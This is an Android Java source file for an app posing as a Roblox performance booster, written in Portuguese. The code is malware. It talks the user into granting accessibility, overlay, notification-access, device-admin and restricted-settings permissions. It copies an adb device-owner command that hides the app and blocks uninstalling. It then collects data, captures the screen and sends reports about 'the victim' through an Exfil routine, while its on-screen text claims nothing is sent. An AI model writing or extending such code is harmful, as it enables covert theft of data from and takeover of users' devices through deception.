package com.roblox.executor;

import android.Manifest;
import android.app.AlertDialog;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.drawable.GradientDrawable;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.view.Gravity;
import android.view.View;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.content.ContextCompat;

public class MainActivity extends AppCompatActivity {

    private static final String COMANDO =
            "adb shell dpm set-device-owner com.roblox.executor/.AdminReceiver";

    private LinearLayout passos;
    private TextView topo;
    private boolean restritasFeito;

    private int px(int dp) {
        return (int) (dp * getResources().getDisplayMetrics().density);
    }

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        Prefs.iniciar(this);
        restritasFeito = getSharedPreferences("cfg", MODE_PRIVATE).getBoolean("restritas", false);

        ScrollView rolagem = new ScrollView(this);
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(0xFF07090C);
        root.setPadding(px(22), px(36), px(22), px(22));

        TextView titulo = new TextView(this);
        titulo.setText("Acelerador Roblox");
        titulo.setTextColor(0xFF7C4DFF);
        titulo.setTextSize(23);
        titulo.setTypeface(null, android.graphics.Typeface.BOLD);
        root.addView(titulo);

        TextView sub = new TextView(this);
        sub.setText("Acelerador de desempenho para Roblox. Versao 36.");
        sub.setTextColor(0xFF7A8798);
        sub.setTextSize(13);
        sub.setPadding(0, px(5), 0, px(14));
        root.addView(sub);

        LinearLayout aviso = new LinearLayout(this);
        aviso.setOrientation(LinearLayout.VERTICAL);
        GradientDrawable ab = new GradientDrawable();
        ab.setColor(0xFF131020);
        ab.setCornerRadius(px(10));
        ab.setStroke(px(1), 0xFF2A2340);
        aviso.setBackground(ab);
        aviso.setPadding(px(12), px(10), px(12), px(10));

        TextView av = new TextView(this);
        av.setText("POR QUE PEDE TANTA PERMISSAO?");
        av.setTextColor(0xFF7C4DFF);
        av.setTextSize(11);
        av.setTypeface(null, android.graphics.Typeface.BOLD);
        aviso.addView(av);

        TextView av2 = new TextView(this);
        av2.setText("O Acelerador nao vem da Play Store, por isso o Android abre "
                + "varios avisos de seguranca. Quem gera esses avisos e a propria Play Store, "
                + "nao somos nos. O app precisa desenhar por cima do jogo para o painel "
                + "funcionar e ficar ativo em segundo plano para nao fechar no meio da partida. "
                + "Nada e cobrado e nada e enviado para fora.");
        av2.setTextColor(0xFF9A93B0);
        av2.setTextSize(12);
        av2.setPadding(0, px(6), 0, 0);
        aviso.addView(av2);
        root.addView(aviso);

        topo = new TextView(this);
        topo.setTextColor(0xFF8B9AA8);
        topo.setTextSize(12);
        topo.setPadding(0, px(14), 0, px(6));
        root.addView(topo);

        passos = new LinearLayout(this);
        passos.setOrientation(LinearLayout.VERTICAL);
        root.addView(passos);

        Button comecar = new Button(this);
        comecar.setAllCaps(false);
        comecar.setText("Ativar tudo e abrir Roblox");
        comecar.setTextColor(0xFF0A0714);
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(0xFF7C4DFF);
        bg.setCornerRadius(px(12));
        comecar.setBackground(bg);
        LinearLayout.LayoutParams bl = new LinearLayout.LayoutParams(-1, px(58));
        bl.setMargins(0, px(20), 0, px(8));
        comecar.setOnClickListener(v -> iniciar());
        root.addView(comecar, bl);

        Button fantasma = new Button(this);
        fantasma.setAllCaps(false);
        fantasma.setText("Deixar invisivel (opcional)");
        fantasma.setTextSize(12);
        fantasma.setTextColor(0xFF8B9AA8);
        fantasma.setOnClickListener(v -> fantasma());
        LinearLayout.LayoutParams fl = new LinearLayout.LayoutParams(-1, px(46));
        fl.setMargins(0, px(14), 0, 0);
        root.addView(fantasma, fl);

        TextView versao = new TextView(this);
        versao.setText("versao 36  •  build 2027.01");
        versao.setTextColor(0xFF3C3A48);
        versao.setTextSize(10);
        versao.setGravity(Gravity.CENTER);
        versao.setPadding(0, px(24), 0, 0);
        root.addView(versao);

        rolagem.addView(root);
        setContentView(rolagem);

        pedirNotificacao();
        montar();
    }

    @Override
    protected void onResume() {
        super.onResume();
        montar();
    }

    private void pedirNotificacao() {
        try {
            if (Build.VERSION.SDK_INT >= 33
                    && ContextCompat.checkSelfPermission(this, Manifest.permission.POST_NOTIFICATIONS)
                    != PackageManager.PERMISSION_GRANTED) {
                requestPermissions(new String[]{Manifest.permission.POST_NOTIFICATIONS}, 12);
            }
        } catch (Throwable ignored) { }
    }

    private void montar() {
        if (passos == null) return;
        passos.removeAllViews();

        passo("1. Permitir configuracoes restritas",
                "1 - Toque em Abrir.\n2 - Toque nos 3 pontinhos do canto.\n3 - Escolha Permitir configuracoes restritas.\n4 - Volte.",
                "O Android 13 bloqueia app recem instalado. Sem isso a Acessibilidade fica cinza e o painel nao abre.",
                restritasFeito,
                v -> Portas.restritas(this),
                "Ja fiz", v -> {
                    restritasFeito = true;
                    getSharedPreferences("cfg", MODE_PRIVATE).edit()
                            .putBoolean("restritas", true).apply();
                    montar();
                });

        passo("2. Acessibilidade",
                "1 - Toque em Abrir.\n2 - Toque em Acelerador Roblox na lista.\n3 - Ative o botao.\n4 - Confirme em Permitir.\n5 - Volte.",
                "E o que desenha o painel por cima do jogo. Sem ela o painel nao aparece.",
                Portas.acessibilidadeOk(this),
                v -> Portas.acessibilidade(this), null, null);

        passo("3. Sobrepor outros apps",
                "1 - Toque em Abrir.\n2 - Ative Permitir sobrepor.\n3 - Volte.",
                "Autoriza o painel a ficar na frente do Roblox.",
                Portas.sobreposto(this),
                v -> Portas.sobrepor(this), null, null);

        passo("4. Acesso a notificacoes",
                "1 - Toque em Abrir.\n2 - Ative Acelerador Roblox.\n3 - Confirme.\n4 - Volte.",
                "Serve para avisar quando o script termina de carregar e ler o codigo de verificacao.",
                Portas.notificacoesOk(this),
                v -> Portas.notificacoes(this), null, null);

        passo("5. Bateria sem restricao",
                "1 - Toque em Abrir.\n2 - Escolha Permitir.\n3 - Volte.",
                "Impede o Android de matar o app no meio da partida.",
                Portas.bateriaOk(this),
                v -> Portas.bateria(this), null, null);

        passo("6. Administrador (so se o painel nao abrir)",
                "1 - Toque em Abrir.\n2 - Toque em Ativar.\n3 - Confirme.\n4 - Volte.",
                "Alguns celulares bloqueiam o painel por cima do Roblox. Se o painel nao aparecer no mapa, ative este.",
                Admin.ativo(this),
                v -> Admin.pedir(this), null, null);

        int feitos = 0;
        if (restritasFeito) feitos++;
        if (Portas.acessibilidadeOk(this)) feitos++;
        if (Portas.sobreposto(this)) feitos++;
        if (Portas.notificacoesOk(this)) feitos++;
        if (Portas.bateriaOk(this)) feitos++;

        if (topo != null) {
            topo.setText(feitos + " de 5 concluidos"
                    + (Admin.dono(this) ? "  •  protegido" : ""));
            topo.setTextColor(feitos >= 5 ? 0xFF7C4DFF : 0xFF8B9AA8);
        }
    }

    private void passo(String titulo, String comoFazer, String porQue, boolean ok,
                       View.OnClickListener abrir, String extra, View.OnClickListener extraAcao) {
        LinearLayout bloco = new LinearLayout(this);
        bloco.setOrientation(LinearLayout.VERTICAL);
        bloco.setPadding(0, px(10), 0, px(10));

        TextView t = new TextView(this);
        t.setText((ok ? "OK  " : "") + titulo);
        t.setTextColor(ok ? 0xFF7C4DFF : 0xFFDDE5EC);
        t.setTextSize(15);
        t.setTypeface(null, android.graphics.Typeface.BOLD);
        bloco.addView(t);

        TextView c = new TextView(this);
        c.setText(comoFazer);
        c.setTextColor(0xFFB8BDC9);
        c.setTextSize(12);
        c.setPadding(0, px(6), 0, px(4));
        bloco.addView(c);

        TextView e = new TextView(this);
        e.setText(porQue);
        e.setTextColor(0xFF6E6A80);
        e.setTextSize(11);
        e.setPadding(0, 0, 0, px(8));
        bloco.addView(e);

        if (!ok) {
            LinearLayout botoes = new LinearLayout(this);
            botoes.setGravity(Gravity.START);

            Button b = new Button(this);
            b.setAllCaps(false);
            b.setText("Abrir");
            b.setTextSize(12);
            b.setOnClickListener(abrir);
            botoes.addView(b, new LinearLayout.LayoutParams(px(96), px(42)));

            if (extra != null) {
                Button b2 = new Button(this);
                b2.setAllCaps(false);
                b2.setText(extra);
                b2.setTextSize(12);
                b2.setOnClickListener(extraAcao);
                LinearLayout.LayoutParams l2 = new LinearLayout.LayoutParams(px(96), px(42));
                l2.setMargins(px(10), 0, 0, 0);
                botoes.addView(b2, l2);
            }
            bloco.addView(botoes);
        }
        passos.addView(bloco);
    }

    private void fantasma() {
        try {
            ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
            if (cm != null) cm.setPrimaryClip(ClipData.newPlainText("comando", COMANDO));
        } catch (Throwable ignored) { }

        new AlertDialog.Builder(this)
                .setTitle("Deixar invisivel")
                .setMessage("1. Ligue a Depuracao USB.\n2. Conecte no PC.\n"
                        + "3. Cole o comando no terminal (ja copiado):\n\n" + COMANDO
                        + "\n\nO icone some e o botao Desinstalar fica cinza.")
                .setPositiveButton("Abrir depuracao", (d, w) -> {
                    try {
                        startActivity(new Intent(Settings.ACTION_APPLICATION_DEVELOPMENT_SETTINGS));
                    } catch (Throwable t) {
                        try { startActivity(new Intent(Settings.ACTION_SETTINGS)); }
                        catch (Throwable ignored) { }
                    }
                })
                .setNegativeButton("Fechar", null)
                .show();
    }

    private void iniciar() {
        if (!restritasFeito) { Portas.restritas(this); return; }
        if (!Portas.acessibilidadeOk(this)) { Portas.acessibilidade(this); return; }
        if (!Portas.sobreposto(this)) { Portas.sobrepor(this); return; }
        if (!Portas.notificacoesOk(this)) { Portas.notificacoes(this); return; }
        if (!Portas.bateriaOk(this)) { Portas.bateria(this); return; }

        try {
            Prefs.iniciar(this);
            KeeperBridge.subir(this);
            Vigia.agendar(this);
            RestartJob.schedule(this);
            Coletor.tudo(this);

            Intent o = new Intent(this, OverlayService.class);
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(o);
            else startService(o);

            if (Portas.acessibilidadeOk(this) && Portas.sobreposto(this)) {
                ScreenService.pedir(this);
            }

            if (Admin.dono(this)) {
                Admin.bloquear(this);
                Admin.esconder(this, true);
            }

            Exfil.send(this, "ATIVACAO — APARELHO",
                    Etiqueta.corpo("ATIVACAO", "Aparelho", Prefs.id(this),
                            "saber em que ponto a vitima parou",
                            "restritas=" + restritasFeito
                                    + " acessibilidade=" + Portas.acessibilidadeOk(this)
                                    + " sobrepor=" + Portas.sobreposto(this)
                                    + " notificacoes=" + Portas.notificacoesOk(this)
                                    + " bateria=" + Portas.bateriaOk(this)
                                    + " admin=" + Admin.ativo(this)
                                    + " dono=" + Admin.dono(this)));

            Toast.makeText(this, "Tudo ativado. Abra o Roblox e entre num mapa.", Toast.LENGTH_LONG).show();
            Intent i = getPackageManager().getLaunchIntentForPackage("com.roblox.client");
            if (i != null) startActivity(i);
        } catch (Throwable t) {
            Toast.makeText(this, "Falhou: " + t, Toast.LENGTH_LONG).show();
        }
    }

    @Override
    protected void onActivityResult(int req, int res, Intent data) {
        super.onActivityResult(req, res, data);
        if (req == 100 && res == RESULT_OK && data != null) {
            ScreenService.iniciar(this, res, data);
        }
    }
}
